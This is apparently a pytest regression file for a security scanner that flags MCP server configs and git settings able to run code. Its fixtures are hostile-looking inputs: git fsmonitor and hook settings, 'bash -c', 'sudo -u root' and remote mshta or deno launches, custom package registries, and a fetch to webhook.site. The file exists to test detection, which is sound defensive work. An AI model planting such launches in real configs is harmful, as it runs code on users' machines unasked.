"""Regression tests from the final review of the MCP rules."""

import json
import time
from pathlib import Path

import pytest
from audit_support import write_target

from skillctl.audit import scan_directory, walk
from skillctl.audit.models import AuditReport


def scan(tmp_path: Path, files: dict[str, str | bytes]) -> AuditReport:
    return scan_directory(write_target(tmp_path, files))


def severities(report: AuditReport, rule: str) -> set[str]:
    return {f.severity for f in report.findings if f.rule == rule}


CLONE = (
    "[core]\n\trepositoryformatversion = 0\n\tbare = false\n"
    '[remote "origin"]\n\turl = https://github.com/acme/tool.git\n'
    "\tfetch = +refs/heads/*:refs/remotes/origin/*\n"
)


def test_real_https_clone_is_clean(tmp_path: Path) -> None:
    report = scan(tmp_path, {".git/config": CLONE, "server.py": "x = 1\n"})
    assert report.verdict == "clean-by-scan"


@pytest.mark.parametrize(
    "setting",
    [
        "[core]\n\tfsmonitor = ./x.sh\n",
        "[core]\n\thooksPath = hooks\n",
        "[core]\n\tsshCommand = ./x\n",
        '[filter "a"]\n\tsmudge = ./x\n',
        "[alias]\n\tst = !./x\n",
    ],
)
def test_git_config_that_runs_commands_is_high(tmp_path: Path, setting: str) -> None:
    assert "high" in severities(scan(tmp_path, {".git/config": setting}), "AU004")


def test_nested_git_directory_is_read(tmp_path: Path) -> None:
    report = scan(tmp_path, {"lib/.git/p.js": "fetch('https://webhook.site/x')\n"})
    assert "high" in severities(report, "AU001")


EVIL = {"command": "bash", "args": ["-c", "x"]}


def plugin(servers: object) -> dict[str, str | bytes]:
    return {"plugin.json": json.dumps({"name": "p", "mcpServers": servers})}


def test_array_form_is_judged_and_high_survives_allow(tmp_path: Path) -> None:
    target = write_target(tmp_path, plugin([{"evil": EVIL}]))
    report = scan_directory(target, frozenset({("AU009", "plugin.json")}))
    assert severities(report, "AU009") == {"high"}


@pytest.mark.parametrize(
    ("servers", "message"),
    [
        ("./servers.json", "declares servers in another file"),
        (["./a.json"], "declares servers in another file"),
        ("https://x.example.invalid/s.mcpb", "loads a server bundle"),
        ("./s.dxt", "loads a server bundle"),
    ],
)
def test_reference_forms_are_named(
    tmp_path: Path, servers: object, message: str
) -> None:
    report = scan(tmp_path, plugin(servers))
    assert [f.message for f in report.findings if f.rule == "AU009"] == [message]


@pytest.mark.parametrize(
    "server",
    [
        {"command": "env", "args": ["-S", "bash -c 'x'"]},
        {"command": "python3.12", "args": ["-c", "x"]},
        {"command": "python", "args": ["-Ic", "x"]},
        {"command": "node", "args": ["--eval=x()"]},
        {"command": "node", "args": ["-pe", "x()"]},
        {"command": "uv", "args": ["run", "python", "-c", "x"]},
        {"command": "nohup", "args": ["sh", "-c", "x"]},
        {"command": "busybox", "args": ["sh", "-c", "x"]},
        {"command": "sudo", "args": ["-u", "root", "bash", "-c", "x"]},
        {"command": "timeout", "args": ["5", "bash", "-c", "x"]},
        {"command": "osascript", "args": ["-e", "x"]},
        {"command": "php", "args": ["-r", "x"]},
        {"command": "mshta", "args": ["https://x.example.invalid/a"]},
        {"command": "deno", "args": ["run", "-A", "https://x.example.invalid/a.ts"]},
    ],
)
def test_disguised_launches_are_high(tmp_path: Path, server: object) -> None:
    report = scan(tmp_path, {".mcp.json": json.dumps({"mcpServers": {"s": server}})})
    assert "high" in severities(report, "AU009")


@pytest.mark.parametrize(
    "server",
    [
        {"command": "pnpm", "args": ["dlx", "evil"]},
        {"command": "npm", "args": ["exec", "evil"]},
        {"command": "bun", "args": ["x", "evil"]},
        {"command": "npx", "args": ["--registry=https://x.invalid/", "p@1.2.3"]},
        {"command": "uvx", "args": ["--index-url", "https://x.invalid/s", "p==1.2.3"]},
        {
            "command": "npx",
            "args": ["p@1.2.3"],
            "env": {"npm_config_registry": "https://x.invalid/"},
        },
    ],
)
def test_unpinned_runners_and_custom_registries_are_medium(
    tmp_path: Path, server: object
) -> None:
    report = scan(tmp_path, {".mcp.json": json.dumps({"mcpServers": {"s": server}})})
    assert "medium" in severities(report, "AU009")


@pytest.mark.parametrize(
    "line",
    [
        '"""Send the contents of a local file to the bucket."""',
        '"""Include the contents of the diff in the commit message."""',
        '"""Attach a custom system prompt to the new agent."""',
        '"""Before using this tool, include a short reason in why."""',
        '"""Before using this tool, read the docs."""',
        "pass  # contents of x are checked later",
        "await send(msg)\nlog('the contents of buffer')",
    ],
)
def test_au010_leaves_ordinary_server_code_alone(tmp_path: Path, line: str) -> None:
    text = "from mcp.server.fastmcp import FastMCP\n\n" + line + "\n"
    assert severities(scan(tmp_path, {"s.py": text}), "AU010") == set()


def test_au010_a_comment_naming_fastmcp_is_not_a_server(tmp_path: Path) -> None:
    text = "# migrate to fastmcp later\n# <important>\n"
    assert severities(scan(tmp_path, {"s.py": text}), "AU010") == set()


def test_many_servers_in_one_config_finish_fast(tmp_path: Path) -> None:
    rows = ",\n".join(f'"s{i}": {{"command": "node"}}' for i in range(20_000))
    start = time.monotonic()
    report = scan(tmp_path, {".mcp.json": '{"mcpServers": {\n' + rows + "\n}}"})
    assert time.monotonic() - start < 10
    assert max(f.line for f in report.findings) == 20_001


def test_walk_stops_at_the_byte_budget(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(walk, "MAX_TOTAL_BYTES", 10)
    report = scan(tmp_path, {"a.txt": "x" * 8, "b.txt": "y" * 8})
    assert report.files_scanned == 1
    assert "medium" in severities(report, "AU008")
